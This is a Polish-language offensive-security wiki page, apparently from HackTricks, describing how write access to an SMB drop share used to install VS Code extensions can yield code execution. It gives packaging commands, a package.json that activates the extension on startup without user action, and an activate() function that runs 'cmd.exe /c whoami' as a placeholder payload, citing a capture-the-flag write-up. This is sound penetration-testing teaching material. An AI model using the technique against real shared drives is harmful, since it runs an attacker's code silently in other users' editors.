# <span class="translation-source-anchor" id="vs-code-extension-drop-share-execution"></span>Wykonanie za pośrednictwem udziału drop dla rozszerzenia VS Code

{{#include ../banners/hacktricks-training.md}}

Rozszerzenia VS Code i rozszerzenia Visual Studio VSSDK korzystają z pakietów `.vsix`, ale używają różnych manifestów i środowisk wykonawczych. Zapisywalny udział SMB typu drop staje się ścieżką do wykonania **tylko wtedy**, gdy inny użytkownik lub zadanie wdrożeniowe zainstaluje z niego pakiety w VS Code. Funkcja `activate()` rozszerzenia zostaje wtedy uruchomiona w hoście rozszerzeń z uprawnieniami tego użytkownika. Samo zapisanie pliku `.vsix` na udziale nie powoduje jego wykonania.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="package-and-activation-workflow"></span>Przepływ pakowania i aktywacji

Najpierw potwierdź wersję VS Code używaną przez odbiorcę oraz to, że udział jest rzeczywiście synchronizowany lub instalowany. Wygeneruj rozszerzenie TypeScript i umieść planowane działanie Node.js w funkcji `activate()`. Użyj zdarzenia aktywacji, które uruchamia się bez polecenia wybranego przez użytkownika, na przykład `onStartupFinished`, a następnie skompiluj i zapakuj rozszerzenie. `engines.vscode` to **bramka zgodności środowiska wykonawczego**; dopasowanie `@types/vscode` do docelowej wersji API jest środkiem zapewniającym zgodność na etapie kompilacji, a nie wymogiem instalacyjnym.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
npx --package yo --package generator-code -- yo code
npm install --save-dev @types/vscode@^1.118.0
npm install -g @vscode/vsce
vsce package
code --install-extension ./example-0.0.1.vsix   # Test locally before delivery
```

W przypadku edytora z uruchomionym VS Code 1.118 odpowiednie pola `package.json` to:<sup>[[1]](#references)[[2]](#references)</sup>

```json
{
  "activationEvents": ["onStartupFinished"],
  "engines": { "vscode": "^1.118.0" },
  "devDependencies": { "@types/vscode": "^1.118.0" }
}
```

Minimalne sprawdzenie `activate()` może wykonać polecenie i zapisać jego wynik w dzienniku z hosta rozszerzenia. Zastąp działanie testowe dopiero po sprawdzeniu, że pakiet został aktywowany na oczekiwanym koncie/w sesji. Zdarzenie `onStartupFinished` uruchamia się po starcie, więc nie stanowi dowodu wykonania, dopóki edytor faktycznie się nie uruchomi, a rozszerzenie nie zostanie zainstalowane i włączone.<sup>[[1]](#references)[[2]](#references)</sup>

```typescript
import { execFile } from 'node:child_process';
export function activate() {
  execFile('cmd.exe', ['/c', 'whoami'], (_err, stdout) => {
    console.log(stdout);
  });
}
export function deactivate() {}
```

Napastnik mający dostęp do zapisu w udziale drop może przesłać przetestowany pakiet i poczekać na zadanie, które go użyje. W przykładzie Checkpoint dostęp do udziału zapewniał przywrócony account; konto o niskich uprawnieniach, używane na początku, miało tylko uprawnienia do odczytu udziału. Nie należy mylić tych dwóch wymagań wstępnych. W przypadku rozszerzeń **Visual Studio** skorzystaj z osobnego rozdziału [Nadużywanie rozszerzeń Visual Studio VSIX](visual-studio-vsix-extension-abuse.md), a nie z tego scenariusza VS Code.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [2] [VS Code - Zdarzenia aktywacji](https://code.visualstudio.com/api/references/activation-events)
- [3] [VS Code - Publikowanie rozszerzeń](https://code.visualstudio.com/api/working-with-extensions/publishing-extension)
